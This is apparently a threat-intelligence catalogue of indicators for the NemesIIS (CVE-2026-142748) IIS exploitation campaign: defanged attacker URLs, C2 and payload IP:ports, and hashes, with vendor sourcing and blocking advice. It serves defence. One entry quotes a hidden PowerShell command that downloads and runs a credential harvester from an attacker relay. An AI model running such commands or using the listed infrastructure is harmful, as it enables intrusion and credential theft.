- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `gs-netcat_x86_64-cygwin_full.zip` (SHA-256 `cbbead3b…`), the public gsocket relay tool, from GitHub. Block the full URL only.

### `hxxps://kaquanhao[.]oss-cn-hongkong[.]aliyuncs[.]com/svchost.exe`

type: url · clusters: [C-04](clusters/C-04-nukerat-oss-bucket.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence high; Huntress IOC CSV, no description (vantage not stated): `svchost.exe` on the NukeRAT delivery bucket. Huntress does not say what the file is or which listed hash it matches.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): `svchost.exe` on the C-04 NukeRAT bucket, also in Huntress's IOC CSV.

### `hxxps://neme[.]excellentboy[.]xyz/nemesiis.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `nemesiis.exe` (SHA-1 `43b17c7e…`, also seen as `cookie_exporter.exe`).

### `hxxps://nemesis-relay[.]coral-86-2[.]workers[.]dev/nc.ps1`

type: url · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served the same `nc.ps1` (SHA-1 `9693fdfa…`) as hxxps://relay[.]coral-86[.]eu[.]org/nc.ps1. An attacker-chosen Cloudflare Workers host: block the full hostname, not `workers[.]dev`.

### `hxxps://nemesis-relay[.]infraestrutura-dab[.]workers[.]dev/nc.ps1`

type: url · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url, c2; first-hand, confidence high; Acronis (endpoint telemetry; IOC table "collector launcher and relay"): launcher and relay of the nms cloud-credential and machine-key collector (Acronis clustering confidence: medium), which on 2026-12-10 posted compressed, encoded secrets to relays on Cloudflare Workers and a free eu[.]org subdomain and switched relays around 13:10 UTC against the same servers without changing the tool. Acronis calls the Portuguese word "infraestrutura" in this name a weak language hint and no more. Sophos lists the same URL serving `nc.ps1`. An attacker-chosen Workers host: block the full hostname, not `workers[.]dev`.; first seen 2026-12-10
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `nc.ps1` (SHA-1 `a1174c36…`). An attacker-chosen Cloudflare Workers host: block the full hostname, not `workers[.]dev`.

### `hxxps://pastebin[.]com/raw/FvX4YQcs`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): Pastebin paste of a batch file (SHA-1 `5220c679…`) that fetches the paste `eEebS72f`. The URL is taken from the hash's note; the CSV's URL row lists it inside a brace list. A public paste site: block the full URL.

### `hxxps://pastebin[.]com/raw/eEebS72f`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): "fetched by" the paste `FvX4YQcs`; holds an ASP file (SHA-1 `9fda2b3d…`). A public paste site: block the full URL.

### `hxxps://pastebin[.]com/raw/h1NE2ku9`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): Pastebin paste holding an ASP file (SHA-1 `7793a247…`). A public paste site: block the full URL.

### `hxxps://pub-9156483da38d45109355f96a7ae12cc1[.]r2[.]dev/agent-windows-stable`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence high; Huntress IOC CSV, no description; the report (victim telemetry, a subset of customers in Update #3) says the Rust miner dropper came from a Cloudflare R2 storage URL, and the IOC table names SHA-256 9b37d451a5ff56a337a5398713326e98b07f70c672e3a1fd642dfc68a016d97b `agent-windows-stable Rust miner dropper`. An attacker-unique R2 bucket host on a shared platform.

### `hxxps://pub-9156483da38d45109355f96a7ae12cc1[.]r2[.]dev/agent-windows.exe`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence high; Huntress IOC CSV, no description (vantage not stated): a second file on the Cloudflare R2 bucket that served the Rust miner dropper; Huntress does not describe it.

### `hxxps://raw[.]githubusercontent[.]com/Hika-sec/potato-exploits/main/bin/SweetPotato/NtApiDotNet.dll`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `NtApiDotNet.dll` (SHA-1 `ce819c4f…`), a library of the public SweetPotato tool, from a public GitHub repository. Block the full URL only.

### `hxxps://raw[.]githubusercontent[.]com/Hika-sec/potato-exploits/main/bin/SweetPotato/SweetPotato.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `SweetPotato.exe` (SHA-1 `db48fa89…`), the public privilege-escalation tool, from a public GitHub repository. Block the full URL only.

### `hxxps://raw[.]githubusercontent[.]com/heker-pro/list-webshell/refs/heads/main/iis_webshell.aspx`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `iis_webshell.aspx` (SHA-1 `ace4e50f…`) from a public GitHub repository of web shells. GitHub is a parent platform: block the full URL only.

### `hxxps://relay[.]coral-86[.]eu[.]org/nc.ps1`

type: url · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `nc.ps1` (SHA-1 `9693fdfa…`), a cloud and Windows credential harvester; the CSV also lists the command `powershell -nop -ep bypass -w hid -c "iex((iwr -usebasicparsing <this URL>).content)` that ran it. eu[.]org is a free subdomain service (our note): block the full hostname.

### `hxxps://ultimatesoft[.]net/dpapimig.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `dpapimig.exe` (SHA-1 `f1f6b8a4…`), which shares its name with a Windows DPAPI migration tool (our note).

### `hxxps://ultimatesoft[.]net/extract64.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `extract64.exe`, also seen as `wsslogon.exe`; the CSV gives three SHA-1 hashes for it (`66b415d0…`, `e6e5165d…`, `20177aa4…`). Whether the domain is attacker-registered or compromised is not stated.

### `hxxps://un[.]info[.]np/users/app_protected_files/af8edbbd-f352-4266-b02d-8c58c5c2206b/profile/20261294730111.aspx`

type: url

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: webshell; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): location of the ASPX webshell (SHA-256 99d8cac47b4375cc521d625fdbb3ef80dd735fb0b698c79b5d43dac1fb974820). Huntress does not say whether the site is a compromised legitimate site, which its name suggests (our reading): block the full URL, not the domain.

### `hxxps://webcast-lou-operating-fellowship[.]trycloudflare[.]com/py2bd/c2py38-v2.8.zip`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): package that `install_user.ps1` downloads and installs (SHA-1 `6c1e473a…`), through a Cloudflare quick tunnel (trycloudflare[.]com, a shared platform): block the full hostname, not the parent domain. The note defangs it as `https[:]//`.

### `hxxps://wispy-glade-2b61[.]leovo9304[.]workers[.]dev/dl/w3pt3.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `w3pt3.exe` (SHA-1 `2ea8a01b…`). An attacker-chosen Cloudflare Workers host: block the full hostname, not `workers[.]dev`.

### `hxxps://www[.]intranetntplc[.]com/meshagents?id=4&meshid=m3FH5eGx7ELM@KuUhOmVRKMsXP8df3O6ERszIj77B@ibk0fKsaIV2oae1VTh4zJE&installflags=0`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served a mesh agent (SHA-1 `f335557e…`). Our note: `/meshagents` with a `meshid` is the agent download of a MeshCentral remote-management server, so this host very likely runs the attacker's MeshCentral; Sophos lists the URL both over HTTPS and with literal `@`. Whether the domain is attacker-registered is not stated.

## ip_port

### `104.243.43[.]115:443`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: other; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "netsvc.exe connections"): one of three hosts the netsrv payload `netsvc.exe` connected to on port 443. Acronis gives no role and says only that the setup resembles a miner installation. Huntress lists this address as a private cryptominer pool. Hosting not stated.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: mining_pool; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): private pool for a cryptominer, which we read as attacker-run rather than a public pool. Huntress does not say which miner used it. Hosting not stated.

### `118.193.77[.]16:2053`

type: ip_port · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (low)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: mining_pool; first-hand, confidence medium; Field Effect (victim telemetry and script analysis; Update 11): pool endpoint in the miner configuration staged by `install.ps1`; no connection observed.

### `129.226.91[.]205:8081`

type: ip_port

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress (victim telemetry, one incident): PowerShell reverse shell endpoint on a domain controller, where the operator then checked SentinelOne rollback snapshot settings, which Huntress calls a common ransomware precursor. Hosting not stated.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one); SAME-EVENT?: Acronis (Acronis lists the same reverse-shell endpoint for `rb.ps1` with no victim or date, so possibly the same incident, our reading)
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: c2; first-hand, confidence medium; Acronis (endpoint telemetry; long tail of smaller operators; no date or host count); IOC table "rb.ps1 reverse shell": a PowerShell reverse shell, `rb.ps1`, connected here. Huntress reports the same endpoint, a shared attacker C2, in one incident on a domain controller; Acronis gives no victim or date to compare, so this may be the same incident (our reading). Hosting not stated.; SAME-EVENT?: Huntress (same reverse-shell endpoint; Acronis gives no victim or date, so possibly the same incident, our reading); SAME-EVENT?: Field Effect (via researchers) (relays the same incident as Huntress)
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; relayed, confidence medium; Field Effect relays unnamed researchers (Update 4 and IOC table; vantage not stated) in wording that matches Huntress's report (our reading): PowerShell reverse shell on a domain controller, where the threat actor "reportedly" checked SentinelOne rollback snapshot settings. Hosting not stated.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one); SAME-EVENT?: Acronis (Acronis lists the same reverse-shell endpoint for `rb.ps1` with no victim or date, so possibly the same incident, our reading)

### `132.243.175[.]158:8008`

type: ip_port · clusters: [C-16](clusters/C-16-finalnimagent-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: payload_host; first-hand, confidence medium; Sophos (customer telemetry; report text): payload source of `certutil` downloads of `finalnimagent.exe` (saved as `iis2.exe`) and of a Base64-encoded file decoded to `conhost.exe`; each command wrote output and errors to files named `o` and `e` in the temporary folder and appended `nemesiis-end` to the output file (the `NEMESIIS-END` output wrapper). Field Effect relays this (row `Field Effect (via Sophos)`): one sighting, not two. Hosting not stated.
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload_host; first-hand, confidence medium; Acronis (endpoint telemetry; long tail, not one of its eight clusters; no date or host count): source of the Nim implant `FinalNimAgent.exe`, saved as `iis2.exe`. Hosting not stated.
- [Field Effect (via Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect credits Sophos (IOC table; vantage not stated): payload source. The same table credits Sophos with `certutil.exe` downloading `finalnimagent.exe` and saving it as `iis2.exe`; Field Effect does not say the two rows are one download. Hosting not stated.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress IOC CSV, no description (vantage not stated); the report's IOC table shows it serving `FinalNimAgent.exe`. Hosting not stated.

### `134.255.225[.]217:8082`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress IOC CSV, no description (vantage not stated); the report's IOC table shows it serving `netsrv.exe` and `tesst.json`. Hosting not stated.

### `141.95.72[.]59:443`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (low) · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: other; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "netsvc.exe connections"): one of three hosts the netsrv payload `netsvc.exe` connected to on port 443. Acronis gives no role and says only that the setup resembles a miner installation; it may be a mining pool, public or private (our reading). No attacker role stated, so not marked for blocking. Hosting not stated.

### `144.31.6[.]10:7444`

type: ip_port · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: c2; first-hand, confidence medium; Acronis (endpoint telemetry and script analysis; Acronis clustering confidence high; ours: medium); IOC table "stealer C2": C2 in the infostealer's plaintext configuration, written `hxxp://144.31.6[.]10:7444`, with a 30-second beacon; its `/commands` endpoint lets the operator send a file (PowerShell, VBScript or JScript, batch, MSI, HTA or executable) that the script writes to disk and runs hidden. Several servers kept beaconing for more than 16 hours; Acronis saw no second stage delivered on the servers it examined. Hosting not stated.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: c2; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): information stealer command and control (the Filebin stealer, our reading; Acronis reports the same).

### `149.56.17[.]168:8384`

type: ip_port

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): host serving `Administrator_svc.ps1`, `recovery-stage.ps1` and `EfsRuntime.cs.gz` under one `/t/<64-hex token>/` path; the CSV also lists `/u/` result and status URLs on it. Hosting not stated.

### `15.235.234[.]199:443`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (low) · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: other; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "netsvc.exe connections"): one of three hosts the netsrv payload `netsvc.exe` connected to on port 443. Acronis gives no role and says only that the setup resembles a miner installation; it may be a mining pool, public or private (our reading). No attacker role stated, so not marked for blocking. Hosting not stated.

### `156.246.93[.]111:8081`

type: ip_port · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (low)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry; Update 10): first port `install.ps1` was downloaded from, before port 80.

### `172.245.80[.]44:443`

type: ip_port · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: c2; first-hand, confidence medium; Acronis (endpoint telemetry, one Asia-Pacific server; IOC table "C2 after the PsRun loader"): five minutes after the nms recon, the same session ran `rundll32 C:\Windows\Temp\ps_7194d050.dat,PsRun`, after which PowerShell connected here. Hosting not stated.; first seen 2026-12-10
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: c2; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): credential collector endpoint, with markers `nms-6f2a91c4` and `NEM_C2` and script `nemesis_collect.ps1` (Acronis reports the same).

### `180.71.194[.]241:1999`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry): port of the decimal-address script download (`hxxp://3024601841:1999/c`). Hosting not stated.

### `180.71.194[.]241:4999`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress IOC CSV, no description (vantage not stated); the report's IOC table shows it serving the miner batch script `f` at path `/s`. Hosting not stated.
- [Field Effect (via Arctic Wolf and Elastic)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays Arctic Wolf and Elastic (vantage not stated): the address serves payloads under `/s` on ports 4999, 5999 and 9999. Hosting not stated.

### `180.71.194[.]241:5999`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Field Effect (via Arctic Wolf and Elastic)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays Arctic Wolf and Elastic (vantage not stated): the address serves payloads under `/s` on ports 4999, 5999 and 9999. Hosting not stated.

### `180.71.194[.]241:9999`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Field Effect (via Arctic Wolf and Elastic)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays Arctic Wolf and Elastic (vantage not stated): the address serves payloads under `/s` on ports 4999, 5999 and 9999. Hosting not stated.

### `193.239.166[.]54:81`

type: ip_port

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress IOC CSV (added 2026-12-11): C2 used by `nms_stage.exe` (SHA-256 65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a). Vantage not stated; hosting not stated.

### `38.242.137[.]130:7000`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress IOC CSV, no description (vantage not stated); the report's IOC table shows it serving `netsrv.exe`. Hosting not stated.

### `38.33.137[.]165:21053`

type: ip_port · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium)

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: c2; first-hand, confidence medium; Rapid7 beacon configuration (sample analysis): Cobalt Strike 4.4 `windows-beacon_http-reverse_http` C2, given as `Server` 38.33.137[.]165 and `Port` 21053 in separate fields (joined by us). Hosting not stated.
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: c2; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "Cobalt Strike C2", listed without credit): the beacon of the Validate operation calls back here; only a few servers produced live beacons from `powershell.exe`, all between 12:18 and 16:01 UTC on 2026-12-09. Rapid7 lists the same C2 from its own telemetry. Hosting not stated.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: c2; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): Cobalt Strike command and control (Rapid7 and Acronis report the same).

### `38.76.210[.]37:4434`

type: ip_port

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: c2; first-hand, confidence medium; Acronis (endpoint telemetry; long tail of smaller operators; no date or host count); IOC table "WDSEnum side-load C2". Hosting not stated.

### `45.248.9[.]172:8518`

type: ip_port

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry): payload source port of the `certutil.exe` download of `cve.exe` (attempted, blocked). Hosting not stated.

### `59.96.60[.]100:6767`

type: ip_port · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress IOC CSV, no description (vantage not stated); the report's IOC table shows it serving the miner batch script `f` at path `/f`. Hosting not stated.

### `91.213.189[.]7:4445`

type: ip_port · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: c2; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): callback listener. The tools ask a target to fetch a URL on this port whose path is `/nms` followed by the request's random value; the listener records who calls. On 2026-12-13 the callback was sent to 72 and then 513 targets; the listener outputs Lupovis reviewed hold no callback.; first seen 2026-12-13T16:36Z; last seen 2026-12-13T20:11Z

### `91.213.189[.]7:8899`

type: ip_port · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: payload_host; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): HTTP payload staging, from which victims fetched GodPotato, PrintSpoofer and `egress_test.txt` (privilege escalation on five servers in Indonesia and Singapore) and to which the `SvcTelemetry.dll` delivery pointed.; first seen 2026-12-11T21:33Z; last seen 2026-12-12T16:14Z

### `91.213.189[.]7:9001`

type: ip_port · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: c2; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): callback port of the `SvcTelemetry.dll` DLL beacon. Nothing Lupovis reviewed shows the DLL loading or calling back.

### `91.213.189[.]7:9443`

type: ip_port · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: c2; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): listener for the C# reverse beacon compiled on two Indonesian servers; both attempts failed (`IMPLANT-COMPILE-FAIL`, `INPROC-ABORT-NO-EXE`) and the listener log holds no check-in.; first seen 2026-12-12T00:12Z; last seen 2026-12-12T04:28Z

## sha256

### `02c0fd66befa3ef31122fa7dcecf43510c1f067e93e43a0427ef98a72bcdecb0`

type: sha256

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: webshell; first-hand, confidence high; Field Effect (victim telemetry): `default_jsbg.ashx`, computed by Field Effect from the Base64 in the write command (not from a file recovered on disk).

### `08647765735ed01360a42d314b5e322ce38be7ae93f3c6031d26349f1f764856`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): one of ten SHA-256 hashes of the fileless loader operator's tooling; the table does not say which file each is.

### `0b197845e99680fea65f703410a63b44dfee66341ca3ee240127f6d6ce27c2dc`

type: sha256 · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

